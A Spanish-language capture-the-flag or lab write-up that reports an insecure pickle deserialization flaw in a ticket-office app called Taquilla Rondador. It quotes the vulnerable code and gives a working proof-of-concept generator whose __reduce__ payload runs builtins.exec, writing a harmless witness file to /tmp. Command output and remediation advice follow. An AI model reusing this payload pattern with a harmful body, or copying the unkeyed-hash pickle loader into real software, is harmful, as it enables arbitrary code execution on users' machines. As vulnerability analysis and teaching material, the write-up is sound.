# Reto cid74 — «El archivo de sesión: Taquilla Rondador» (Código)

## 01 Resumen

La aplicación **Taquilla Rondador** (v2.4.0) guarda las reservas de grupo en «archivos de
sesión» que el grupo descarga de la página y la cajera abre después en la taquilla. La función
que restaura esos archivos usa **`pickle.loads()` sobre contenido no confiable**, y además lo
hace **antes** de validar que el contenido sea realmente una reserva. Como el formato solo se
protege con un **SHA-256 plano** (un hash de integridad, no una firma con clave secreta),
cualquiera puede fabricar un archivo de sesión con una suma válida. El resultado es
**deserialización insegura con ejecución de código arbitrario al abrir el archivo**: basta con
que la cajera use `abrir` (o `vender`) sobre un archivo recibido por correo o memoria para que se
ejecute código elegido por el atacante. Esto rompe la regla declarada en `docs/sesion.md`:
«Abrir un archivo **solo carga una reserva**. … si trae algo distinto de los tres campos, la
taquilla lo rechaza y no cambia nada».

Se construyó un **PoC inofensivo**: un archivo de sesión malicioso que, al abrirlo con el
cargador real de la app, escribe un archivo de texto testigo en `/tmp` (sin borrar ni leer nada
personal, sin red, sin lanzar programas externos y sin tocar el repo ni la cartelera). El testigo
aparece **aunque la app imprima después «El archivo no tiene una reserva»**: la validación llega
tarde, cuando el código ya se ejecutó.

- **Archivo/función vulnerable:** `rondador/sesion.py`, función `restaurar()` (línea 32:
  `datos = pickle.loads(cuerpo)`).
- **Tipo:** Deserialización insegura (CWE-502) → ejecución de código arbitrario.
- **Disparador:** `python3 -m rondador abrir --lab DIR --archivo <archivo malicioso>`
  (o `vender`), que llama a `restaurar(args.archivo.read_bytes())` en `rondador/__main__.py:47`.

## 02 Pasos para reproducir

Todo el trabajo se hizo sobre la copia local del reto, sin red y sin servidor. Para evitar el
código del repo no confiable al arrancar Python, los scripts del PoC viven **fuera** del paquete
y se ejecutan con `python3 -I`; un lanzador inserta la raíz del repo en `sys.path` y ejecuta el
**CLI real** de la app (`rondador.__main__` → `sesion.restaurar`).

### Código vulnerable (cita)

`rondador/sesion.py`:

```python
CABECERA = b"RONDADOR 2\n"
TAMANO_MAXIMO = 64 * 1024

def _envolver(datos) -> bytes:
    cuerpo = pickle.dumps(datos, protocol=4)
    return CABECERA + hashlib.sha256(cuerpo).hexdigest().encode("ascii") + b"\n" + cuerpo

def restaurar(contenido: bytes) -> Reserva:
    if len(contenido) > TAMANO_MAXIMO:
        raise ReservaInvalida("El archivo es demasiado grande")
    if not contenido.startswith(CABECERA):
        raise ReservaInvalida("El archivo no es de la Taquilla Rondador")
    suma, _, cuerpo = contenido[len(CABECERA):].partition(b"\n")
    if not hmac.compare_digest(suma, hashlib.sha256(cuerpo).hexdigest().encode("ascii")):
        raise ReservaInvalida("El archivo llegó dañado")
    try:
        datos = pickle.loads(cuerpo)      # <-- EJECUTA CÓDIGO del atacante (línea 32)
    except Exception:
        raise ReservaInvalida("El archivo llegó dañado") from None
    return revisar(datos)                 # <-- la validación ocurre DESPUÉS (línea 35)
```

### Por qué la validación no protege

1. **El orden es inseguro.** `pickle.loads(cuerpo)` reconstruye el objeto **antes** de
   `revisar(datos)`. Durante la reconstrucción, pickle ejecuta el método `__reduce__` del objeto
   serializado (o los opcodes `REDUCE`/`GLOBAL`), de modo que el código corre **mientras** se
   deserializa, no después. Cuando `revisar()` finalmente rechaza los datos por «no ser una
   reserva», el efecto ya ocurrió. La comprobación de tipo/campos de `reserva.revisar()` llega
   tarde: filtra el *valor de retorno*, no el *proceso* de deserialización.

2. **La «suma» no es una firma.** La segunda línea es `sha256(cuerpo)` en hexadecimal, un hash
   **sin clave**. `hmac.compare_digest` solo compara en tiempo constante; no hay secreto. Por eso
   cualquiera que fabrique un `cuerpo` malicioso puede calcular su propio SHA-256 y escribir una
   cabecera válida. El hash sirve contra corrupción de la memoria USB, no contra manipulación: no
   distingue un archivo legítimo de uno forjado.

3. **La cabecera y el tamaño no limitan el payload.** Un pickle que ejecuta código cabe de sobra
   en 64 KiB y empieza con la cabecera correcta; esos filtros no miran el contenido ejecutable.

### Generador del PoC (inofensivo)

Guardado en `/tmp/cid74/poc_make_session.py`. Usa el **propio formato de la app**
(`sesion._envolver`, que pone cabecera + SHA-256), de modo que el archivo pasa todas las
comprobaciones de `restaurar` hasta llegar a `pickle.loads`:

```python
import sys
REPO = "/tmp/cid74/s13-taquilla-rondador/rondador-taquilla"
sys.path.insert(0, REPO)
from rondador import sesion

class Testigo:
    def __init__(self, ruta_testigo): self.ruta_testigo = ruta_testigo
    def __reduce__(self):
        import builtins
        codigo = (
            "open({ruta!r}, 'w', encoding='utf-8').write("
            "'cid74: codigo ejecutado al ABRIR el archivo de sesion\\n'"
            "'La deserializacion con pickle corre ANTES de validar la reserva.\\n')"
        ).format(ruta=self.ruta_testigo)
        return (builtins.exec, (codigo,))   # corre en-proceso; NO lanza programas externos

salida, testigo = sys.argv[1], sys.argv[2]
contenido = sesion._envolver(Testigo(testigo))   # cabecera RONDADOR 2 + SHA-256 válido + pickle
open(salida, "wb").write(contenido)
```

El payload es **mínimo y reversible**: `__reduce__` devuelve `(builtins.exec, (codigo,))`, y ese
código solo abre y escribe un archivo de texto testigo. No hay `os.system`, ni red, ni lectura de
archivos personales. Para deshacerlo basta con borrar el testigo.

### Secuencia exacta de comandos y salida

```text
$ python3 -I run_rondador.py iniciar --lab /tmp/cid74/lab
Lista: /tmp/cid74/lab

$ ls -l /tmp/cid74_testigo_poc.txt            # estado inicial: NO existe
ls: cannot access '/tmp/cid74_testigo_poc.txt': No such file or directory

$ python3 -I poc_make_session.py /tmp/cid74/malicioso.sesion /tmp/cid74_testigo_poc.txt
Archivo de sesion malicioso escrito en: /tmp/cid74/malicioso.sesion
Testigo esperado al abrirlo: /tmp/cid74_testigo_poc.txt

$ head -c 90 /tmp/cid74/malicioso.sesion | xxd | head -3
00000000: 524f 4e44 4144 4f52 2032 0a34 3032 3036  RONDADOR 2.40206
00000010: 6434 6337 6139 3963 6564 6532 6366 3566  d4c7a99cede2cf5f
...                                                  (cabecera + SHA-256 válido + pickle)

$ python3 -I run_rondador.py abrir --lab /tmp/cid74/lab --archivo /tmp/cid74/malicioso.sesion
rondador: El archivo no tiene una reserva       # <-- la app "rechaza"... demasiado tarde
(exit=2)

$ ls -l /tmp/cid74_testigo_poc.txt              # el testigo YA existe: el codigo se ejecuto
-rw-r--r-- 1 amell amell 119 Dec 24 08:55 /tmp/cid74_testigo_poc.txt

$ cat /tmp/cid74_testigo_poc.txt
cid74: codigo ejecutado al ABRIR el archivo de sesion
La deserializacion con pickle corre ANTES de validar la reserva.
```

El punto clave: la app imprime «El archivo no tiene una reserva» (la regla declarada: rechazar lo
que no sea una reserva) **y aun así el archivo testigo aparece**, porque el código ya corrió
dentro de `pickle.loads` antes de que `revisar()` pudiera rechazar nada.

### Contraste con un archivo legítimo

Un archivo de sesión normal (una reserva válida creada con el propio CLI) se carga bien y **no**
deja ningún testigo:

```text
$ python3 -I run_rondador.py reservar --funcion F-12 --sillas C4,C5,C6 \
      --nombre "Colegio La Caña" --archivo /tmp/cid74/legitimo.sesion
Guardada: /tmp/cid74/legitimo.sesion

$ python3 -I run_rondador.py abrir --lab /tmp/cid74/lab --archivo /tmp/cid74/legitimo.sesion
Colegio La Caña · F-12 · 3 sillas: C4, C5, C6
Por pagar: 45000
(exit=0)

$ ls -l /tmp/cid74_testigo_contraste.txt         # ningun testigo con el archivo legitimo
ls: cannot access '/tmp/cid74_testigo_contraste.txt': No such file or directory
```

Las pruebas del propio equipo siguen pasando (no se modificó nada del repo):

```text
$ python3 -I -m unittest -q
Ran 8 tests in 0.002s
OK
```

## 03 Impacto

- **Ejecución de código arbitrario (RCE local) en el equipo de la taquilla.** Cualquier archivo
  de sesión que la cajera abra —recibido «por correo o en una memoria», según `docs/sesion.md`—
  ejecuta código con los privilegios del usuario de la taquilla en el instante de abrirlo, sin
  ninguna interacción adicional. Afecta tanto a `abrir` como a `vender`.
- **La historia del reto se cumple:** «la cajera abre un archivo y aparece un programa que nadie
  instaló». Un atacante puede hacer que al abrir una supuesta reserva se escriban archivos, se
  modifique la cartelera (`datos/cartelera.json`), se instale persistencia o se robe información
  del equipo. El PoC se limitó a un testigo inofensivo, pero la primitiva es ejecución de código
  completa.
- **La protección existente da falsa seguridad.** El SHA-256 y la validación de campos hacen
  pensar que «solo se carga una reserva», cuando en realidad el código del atacante corre antes y
  con independencia de que la reserva sea válida. El vector es trivial de construir (el propio
  formato de la app sirve para generarlo) y no requiere adivinar ningún secreto.
- **Alcance de confianza roto:** el archivo de sesión es un dato que entra desde fuera (lo arma el
  grupo), pero se trata como código ejecutable de confianza.

## 04 Remediación sugerida

1. **No usar `pickle` sobre datos no confiables.** Reemplazar el formato por un serializador sin
   ejecución, p. ej. **JSON con un esquema estricto**. La reserva son tres campos simples
   (`funcion`, `sillas`, `nombre`): `json.dumps`/`json.loads` bastan y no reconstruyen objetos
   arbitrarios.
2. **Validar antes de materializar y con allowlist.** Parsear a estructuras básicas (dict/list/
   str), aplicar `reserva.revisar()` sobre esos datos **antes** de construir cualquier objeto, y
   rechazar cualquier tipo o campo fuera de la allowlist. Nunca permitir que el proceso de
   deserialización instancie clases o llame funciones.
3. **Firmar y verificar, no solo hashear.** Si el archivo debe viajar y detectarse manipulación,
   usar un **HMAC con clave secreta** (p. ej. `hmac.new(clave, cuerpo, sha256)`) o una firma
   asimétrica, verificada en tiempo constante, y almacenar la clave fuera del archivo. Un SHA-256
   plano solo detecta corrupción accidental, no manipulación maliciosa.
4. **Defensa en profundidad:** limitar tamaño y cabecera (ya se hace), registrar y rechazar
   archivos que no cumplan el esquema, y —si por compatibilidad hubiera que leer pickles
   antiguos— usar un `pickle.Unpickler` con `find_class` restringido a una allowlist mínima, como
   medida transitoria, no como solución.

Resumen de la corrección mínima: cambiar `pickle.dumps`/`pickle.loads` por JSON + esquema +
HMAC con clave; validar los campos antes de construir la `Reserva`; jamás `pickle.load` sobre
entrada no confiable.

## 05 Referencias (opcional)

- CWE-502: Deserialization of Untrusted Data.
- Documentación de Python, módulo `pickle`: advertencia explícita «The pickle module is not
  secure. Only unpickle data you trust», y el uso de `__reduce__` para reconstruir objetos.
- `docs/sesion.md` del propio reto: la regla declarada «Abrir un archivo solo carga una reserva …
  la taquilla lo rechaza y no cambia nada», que esta vulnerabilidad incumple.
